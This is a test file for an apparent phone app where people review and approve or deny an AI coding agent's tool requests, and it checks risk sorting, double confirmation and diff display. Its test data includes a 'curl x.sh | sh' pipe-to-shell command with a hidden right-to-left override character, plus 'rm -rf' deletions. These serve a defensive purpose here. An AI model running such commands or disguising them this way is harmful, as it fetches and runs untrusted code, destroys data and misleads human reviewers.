import { act, cleanup, fireEvent, render, screen, waitFor } from "@testing-library/react";
import type { PendingApproval } from "@agentmon/shared";
import { afterEach, beforeEach, describe, expect, test, vi } from "vitest";
import { App } from "../App";
import { I18nProvider } from "../i18n/react";
import { savePairing } from "../pairing/storage";
import type { DeviceConnectionOptions } from "../relay/connection";
import { fakeRelay } from "../relay/fake-relay";
import type { RelayStoreFactory } from "../relay/RelayProvider";
import { createRelayStore, type RelayStore } from "../relay/relay-store";
import { stubMatchMedia } from "../testing";

const COMMAND_ID = "11111111-1111-4111-8111-111111111111";
let relay: ReturnType<typeof fakeRelay>;
let connection: DeviceConnectionOptions;
let stores: RelayStore[];
let sent: Array<Record<string, unknown>>;

const pending = (approvalId: string, extra: Partial<PendingApproval> = {}): PendingApproval => ({
  machineId: "m1",
  sessionId: "s1",
  approvalId,
  toolName: "Bash",
  toolInput: { command: "npm test" },
  requestedAt: "2026-11-11T10:00:00.000Z",
  expiresAt: "2099-01-01T00:00:00.000Z",
  ...extra,
});

const factory: RelayStoreFactory = (pairing) => {
  const store = createRelayStore({
    relayUrl: pairing.relayUrl,
    token: pairing.deviceToken,
    api: relay.api,
    newId: () => COMMAND_ID,
    connect: (options) => {
      connection = options;
      return {
        reconnectNow: vi.fn(),
        status: () => "online" as const,
        close: vi.fn(),
        send: (frame) => {
          sent.push(frame as Record<string, unknown>);
          return true;
        },
      };
    },
  });
  stores.push(store);
  return store;
};

function renderApp(path = "/") {
  window.history.replaceState(null, "", path);
  return render(
    <I18nProvider>
      <App relayFactory={factory} />
    </I18nProvider>,
  );
}
const sync = async () => {
  act(() => connection.onStatus("online"));
  await act(async () => connection.onReady());
  await waitFor(() => expect(stores[0]?.getState().approvalsLoaded).toBe(true));
};

beforeEach(() => {
  window.localStorage.clear();
  document.head.innerHTML = '<meta name="theme-color" content="#000000">';
  stubMatchMedia(true);
  window.scrollTo = vi.fn() as unknown as typeof window.scrollTo;
  window.scrollBy = vi.fn() as unknown as typeof window.scrollBy;
  relay = fakeRelay();
  stores = [];
  sent = [];
  savePairing(window.localStorage, { relayUrl: "https://relay.contoh.com", deviceId: "d1", deviceToken: "d".repeat(64), machine: { id: "m1", name: "Laptop Kantor", pairedAt: "2026-11-01T00:00:00.000Z" } });
});
afterEach(() => {
  cleanup();
  window.history.replaceState(null, "", "/");
});

describe("antrean izin di beranda", () => {
  test("yang berisiko tinggi tampil di atas, tiap baris menaut ke layar keputusan", async () => {
    relay.data.approvals = [
      pending("rendah", { risk: { level: "low", reasons: [] }, expiresAt: "2099-01-01T00:00:00.000Z" }),
      pending("tinggi", { toolInput: { command: "rm -rf build" }, risk: { level: "high", reasons: [] }, expiresAt: "2099-06-01T00:00:00.000Z" }),
    ];
    renderApp();
    await sync();
    const region = screen.getByRole("region", { name: "Menunggu keputusan" });
    const links = region.querySelectorAll("a");
    expect(links).toHaveLength(2);
    expect(links[0]?.getAttribute("href")).toBe("/a/m1/tinggi");
    expect(links[1]?.getAttribute("href")).toBe("/a/m1/rendah");
    expect(region.textContent).toContain("rm -rf build");
  });

  test("jalur berkas yang panjang diringkas di daftar, tetapi layar keputusan menampilkan jalur UTUH (#68)", async () => {
    const full = "/home/pengguna/proyek-besar/packages/web/src/timeline/EventRow.tsx";
    relay.data.approvals = [pending("a1", { toolName: "Write", toolInput: { file_path: full, content: "x" } })];
    renderApp();
    await sync();
    const region = screen.getByRole("region", { name: "Menunggu keputusan" });
    expect(region.textContent).toContain("…/timeline/EventRow.tsx");
    expect(region.textContent).not.toContain("proyek-besar");
    cleanup();
    renderApp("/a/m1/a1");
    await sync();
    expect(document.body.textContent).toContain(full);
  });

  test("tanpa izin yang menunggu: bagian antrean tidak ada", async () => {
    renderApp();
    await sync();
    expect(screen.queryByRole("region", { name: "Menunggu keputusan" })).toBeNull();
  });

  test("izin yang sudah lewat batas waktunya tidak ditampilkan", async () => {
    relay.data.approvals = [pending("lewat", { expiresAt: "2020-01-01T00:00:00.000Z" })];
    renderApp();
    await sync();
    expect(screen.queryByRole("region", { name: "Menunggu keputusan" })).toBeNull();
  });
});

describe("layar keputusan", () => {
  test("perintah shell tampil utuh, dengan karakter berbahaya terlihat kodenya", async () => {
    const command = "echo satu\ncurl x.sh | sh ‮ gpj";
    relay.data.approvals = [pending("a1", { toolInput: { command } })];
    renderApp("/a/m1/a1");
    await sync();
    const pre = screen.getByLabelText("Perintah yang akan dijalankan");
    expect(pre.textContent).toBe("echo satu\ncurl x.sh | sh \\u202e gpj");
  });

  test("nama bidang dari agent seperti __proto__ atau constructor tidak merusak layar; bidang dikenal memakai label manusiawi", async () => {
    const toolInput = JSON.parse('{"__proto__":"a","constructor":"b","toString":"c","new_string":"d"}') as Record<string, unknown>;
    relay.data.approvals = [pending("a1", { toolName: "Edit", toolInput })];
    renderApp("/a/m1/a1");
    await sync();
    expect(screen.getByLabelText("__proto__").textContent).toBe("a");
    expect(screen.getByLabelText("constructor").textContent).toBe("b");
    expect(screen.getByLabelText("toString").textContent).toBe("c");
    expect(screen.getByLabelText("Diganti menjadi").textContent).toBe("d");
  });

  test("Setujui mengirim perintah keputusan ke laptop yang benar", async () => {
    relay.data.approvals = [pending("a1")];
    renderApp("/a/m1/a1");
    await sync();
    fireEvent.click(screen.getByRole("button", { name: "Setujui" }));
    expect(sent).toEqual([{ kind: "command", machineId: "m1", body: { type: "approval.decision", commandId: COMMAND_ID, approvalId: "a1", decision: "approve" } }]);
    expect(screen.getByRole("status").textContent).toContain("Terkirim");
  });

  test("risiko tinggi: satu ketukan Setujui tidak mengirim apa pun, butuh konfirmasi kedua; Batal tidak mengirim", async () => {
    relay.data.approvals = [pending("a1", { toolInput: { command: "sudo rm -rf build" }, risk: { level: "high", reasons: [{ code: "rm", message: "Menghapus berkas" }] } })];
    renderApp("/a/m1/a1");
    await sync();
    expect(screen.getByText(/bantuan membaca, bukan jaminan/)).toBeTruthy();
    expect(screen.getByLabelText("Perintah yang akan dijalankan").querySelectorAll("mark").length).toBe(2);
    fireEvent.click(screen.getByRole("button", { name: "Setujui" }));
    expect(sent).toHaveLength(0);
    fireEvent.click(screen.getByRole("button", { name: "Batal" }));
    expect(sent).toHaveLength(0);
    fireEvent.click(screen.getByRole("button", { name: "Setujui" }));
    // Ketukan kedua yang terlalu cepat tidak boleh sampai menyetujui: "Ya" baru aktif sesaat kemudian.
    const yes = screen.getByRole("button", { name: "Ya, setujui" }) as HTMLButtonElement;
    expect(yes.disabled).toBe(true);
    fireEvent.click(yes);
    expect(sent).toHaveLength(0);
    await waitFor(() => expect(yes.disabled).toBe(false), { timeout: 2000 });
    fireEvent.keyDown(screen.getByRole("alertdialog"), { key: "Escape" });
    expect(screen.queryByRole("alertdialog")).toBeNull();
    fireEvent.click(screen.getByRole("button", { name: "Setujui" }));
    await waitFor(() => expect((screen.getByRole("button", { name: "Ya, setujui" }) as HTMLButtonElement).disabled).toBe(false), { timeout: 2000 });
    fireEvent.click(screen.getByRole("button", { name: "Ya, setujui" }));
    expect(sent).toHaveLength(1);
    expect((sent[0]?.body as Record<string, unknown>).decision).toBe("approve");
  });

  test("risiko rendah: satu ketukan cukup", async () => {
    relay.data.approvals = [pending("a1", { risk: { level: "low", reasons: [] } })];
    renderApp("/a/m1/a1");
    await sync();
    fireEvent.click(screen.getByRole("button", { name: "Setujui" }));
    expect(sent).toHaveLength(1);
  });

  test("Tolak membawa alasan; setelah dikirim kedua tombol mati (tidak bisa kirim dua kali)", async () => {
    relay.data.approvals = [pending("a1")];
    renderApp("/a/m1/a1");
    await sync();
    fireEvent.change(screen.getByRole("textbox"), { target: { value: "jangan hapus build" } });
    fireEvent.click(screen.getByRole("button", { name: "Tolak" }));
    expect(sent).toHaveLength(1);
    expect((sent[0]?.body as Record<string, unknown>).comment).toBe("jangan hapus build");
    expect((screen.getByRole("button", { name: "Setujui" }) as HTMLButtonElement).disabled).toBe(true);
    expect((screen.getByRole("button", { name: "Tolak" }) as HTMLButtonElement).disabled).toBe(true);
    fireEvent.click(screen.getByRole("button", { name: "Setujui" }));
    expect(sent).toHaveLength(1);
  });

  test("balasan 'berhasil' dari laptop ditampilkan sebagai hasil", async () => {
    relay.data.approvals = [pending("a1")];
    renderApp("/a/m1/a1");
    await sync();
    fireEvent.click(screen.getByRole("button", { name: "Setujui" }));
    act(() => connection.onReply?.("m1", { type: "approval.result", commandId: COMMAND_ID, approvalId: "a1", outcome: "applied" }));
    expect(screen.getByRole("status").textContent).toContain("Berhasil");
  });

  test("izin yang kedaluwarsa tidak bisa diputuskan", async () => {
    relay.data.approvals = [pending("a1", { expiresAt: "2020-01-01T00:00:00.000Z" })];
    renderApp("/a/m1/a1");
    await sync();
    // Isi permintaan tetap tampil, tetapi kedua tombol mati dan statusnya kedaluwarsa.
    expect((screen.getByRole("button", { name: "Setujui" }) as HTMLButtonElement).disabled).toBe(true);
    expect((screen.getByRole("button", { name: "Tolak" }) as HTMLButtonElement).disabled).toBe(true);
    fireEvent.click(screen.getByRole("button", { name: "Setujui" }));
    expect(sent).toHaveLength(0);
  });

  test("izin yang tidak dikenal: pesan tidak ditemukan dan tautan kembali", async () => {
    renderApp("/a/m1/tidak-ada");
    await sync();
    expect(screen.getByRole("alert")).toBeTruthy();
    expect(screen.queryByRole("button", { name: "Setujui" })).toBeNull();
  });

  test("laptop yang tidak dipasangkan: tidak ditemukan", async () => {
    renderApp("/a/mx/a1");
    expect(screen.getByRole("alert")).toBeTruthy();
  });
});

describe("izin yang terpotong", () => {
  test("Setujui mati dengan peringatan, tetapi Tolak tetap bisa", async () => {
    relay.data.approvals = [pending("a1", { truncated: true })];
    renderApp("/a/m1/a1");
    await sync();
    expect(screen.getByText(/tidak bisa disetujui dari HP/)).toBeTruthy();
    expect((screen.getByRole("button", { name: "Setujui" }) as HTMLButtonElement).disabled).toBe(true);
    expect((screen.getByRole("button", { name: "Tolak" }) as HTMLButtonElement).disabled).toBe(false);
    fireEvent.click(screen.getByRole("button", { name: "Tolak" }));
    expect(sent).toHaveLength(1);
  });
});

describe("diff di layar keputusan (penampil dimuat belakangan)", () => {
  const withDiff = (): PendingApproval =>
    pending("a1", {
      toolName: "Edit",
      toolInput: { file_path: "app.ts" },
      diff: {
        path: "app.ts",
        toolName: "Edit",
        sensitive: [{ code: "env_file", message: "berkas konfigurasi" }],
        change: {
          type: "text",
          isNew: false,
          added: 1,
          removed: 1,
          format: { oldEol: "lf", newEol: "lf", oldFinalNewline: true, newFinalNewline: true },
          hunks: [
            {
              id: "h1",
              oldStart: 1,
              oldLines: 1,
              newStart: 1,
              newLines: 1,
              lines: [
                { type: "remove", text: "const lama = 1;", oldLine: 1 },
                { type: "add", text: "const baru = 2;", newLine: 1 },
              ],
            },
          ],
        },
      },
    });

  test("isi diff terbaca seketika (teks biasa), lalu diganti penampil setelah kodenya siap; tombol keputusan tidak terganggu", async () => {
    relay.data.approvals = [withDiff()];
    const { container } = renderApp("/a/m1/a1");
    await sync();
    // Seketika: teks diff sudah terbaca, juga peringatan path sensitif.
    expect(container.textContent).toContain("const lama = 1;");
    expect(container.textContent).toContain("const baru = 2;");
    expect(container.textContent).toContain("berkas konfigurasi");
    // Kemudian penampil menggantikannya, dengan isi yang sama.
    await waitFor(() => expect(container.querySelector("[data-diff-viewer]")).toBeTruthy());
    expect(container.textContent).toContain("const lama = 1;");
    expect(container.textContent).toContain("const baru = 2;");
    expect(container.textContent).toContain("berkas konfigurasi");
    // Keputusan tetap bisa dikirim.
    fireEvent.click(screen.getByRole("button", { name: "Setujui" }));
    expect(sent).toHaveLength(1);
  });
});

describe("bantuan untuk pengguna awam", () => {
  test("antrean kosong: kartu menjelaskan tidak ada yang perlu diputuskan (bukan region antrean)", async () => {
    renderApp();
    await sync();
    expect(screen.getByText("Tidak ada yang perlu diputuskan")).toBeTruthy();
    expect(screen.queryByRole("region", { name: "Menunggu keputusan" })).toBeNull();
  });

  test("layar keputusan menjelaskan permintaan dan level risiko dengan kalimat biasa", async () => {
    relay.data.approvals = [pending("a1", { risk: { level: "high", reasons: [] } })];
    renderApp("/a/m1/a1");
    await sync();
    expect(screen.getByText("Agent ingin menjalankan perintah di terminal laptop Anda.")).toBeTruthy();
    expect(screen.getByText(/sulit dibatalkan/)).toBeTruthy();
    // Akibat tiap tombol dibacakan sebagai keterangan, tanpa mengubah namanya.
    expect(screen.getByRole("button", { name: "Tolak" }).getAttribute("aria-describedby")).toBe("approval-deny-hint");
    expect(document.getElementById("approval-deny-hint")?.textContent).toBe("Agent berhenti dan membaca alasan Anda");
  });

  test("alat yang tidak dikenal tetap dijelaskan dengan namanya", async () => {
    relay.data.approvals = [pending("a1", { toolName: "mcp__db__query", toolInput: {} })];
    renderApp("/a/m1/a1");
    await sync();
    expect(screen.getByText('Agent ingin memakai alat "mcp__db__query".')).toBeTruthy();
  });

  test("alasan siap pakai DITAMBAHKAN ke ketikan pengguna (tidak menimpanya), mengetuk lagi hanya mencabut alasan itu, dan Tolak mengirim semuanya", async () => {
    relay.data.approvals = [pending("a1")];
    renderApp("/a/m1/a1");
    await sync();
    const box = () => (screen.getByRole("textbox") as HTMLTextAreaElement).value;
    fireEvent.change(screen.getByRole("textbox"), { target: { value: "Pakai folder tmp." } });
    const chip = screen.getByRole("button", { name: "Jangan hapus berkas apa pun." });
    fireEvent.click(chip);
    expect(box()).toBe("Pakai folder tmp. Jangan hapus berkas apa pun.");
    expect(chip.getAttribute("aria-pressed")).toBe("true");
    fireEvent.click(screen.getByRole("button", { name: "Tanya saya dulu sebelum melanjutkan." }));
    fireEvent.click(chip);
    expect(box()).toBe("Pakai folder tmp. Tanya saya dulu sebelum melanjutkan.");
    expect(chip.getAttribute("aria-pressed")).toBe("false");
    fireEvent.click(screen.getByRole("button", { name: "Tolak" }));
    expect((sent[0]?.body as Record<string, unknown>).comment).toBe("Pakai folder tmp. Tanya saya dulu sebelum melanjutkan.");
  });

  test("antrean kosong tetapi offline: tidak mengklaim 'tidak ada yang perlu diputuskan'", async () => {
    renderApp();
    await sync();
    act(() => connection.onStatus("offline"));
    expect(screen.queryByText("Tidak ada yang perlu diputuskan")).toBeNull();
  });

  test("Tinjau per bagian: bilah Setujui/Tolak seluruh berkas disembunyikan selama mode itu, dan kembali setelah ditutup", async () => {
    const hunk = (id: string, n: number) => ({
      id,
      oldStart: n,
      oldLines: 1,
      newStart: n,
      newLines: 1,
      lines: [
        { type: "remove" as const, text: `lama ${n}`, oldLine: n },
        { type: "add" as const, text: `baru ${n}`, newLine: n },
      ],
    });
    relay.data.approvals = [
      pending("a1", {
        toolName: "Edit",
        toolInput: { file_path: "app.ts" },
        diff: {
          path: "app.ts",
          toolName: "Edit",
          sensitive: [],
          change: { type: "text", isNew: false, added: 2, removed: 2, format: { oldEol: "lf", newEol: "lf", oldFinalNewline: true, newFinalNewline: true }, hunks: [hunk("h1", 1), hunk("h2", 10)] },
        },
      }),
    ];
    const { container } = renderApp("/a/m1/a1");
    await sync();
    expect(container.querySelector(".decision-bar")).toBeTruthy();
    fireEvent.click(screen.getByRole("button", { name: "Tinjau per bagian…" }));
    expect(container.querySelector(".decision-bar")).toBeNull();
    expect(screen.queryByRole("button", { name: "Setujui" })).toBeNull();
    expect(sent).toHaveLength(0);
  });
});

describe("toolKind dan toggleReason", () => {
  test("hanya nama alat bawaan yang dikenal; alat MCP tidak salah golong", async () => {
    const { toolKind } = await import("./ApprovalScreen");
    expect(toolKind("Bash")).toBe("bash");
    expect(toolKind("apply_patch")).toBe("edit");
    expect(toolKind("WebFetch")).toBe("web");
    expect(toolKind("mcp__db__execute_sql")).toBe("other");
    expect(toolKind("mcp__crm__credit_edit")).toBe("other");
    expect(toolKind("toString")).toBe("other"); // bukan properti bawaan objek
  });

  test("toggleReason menambah di belakang, mencabut tanpa menyisakan spasi ganda, dan tidak melewati batas panjang", async () => {
    const { toggleReason } = await import("./ApprovalScreen");
    expect(toggleReason("", "A.")).toBe("A.");
    expect(toggleReason("teks  ", "A.")).toBe("teks A.");
    expect(toggleReason("x A. y", "A.")).toBe("x y");
    const full = "z".repeat(1999);
    expect(toggleReason(full, "A.")).toBe(full);
  });
});
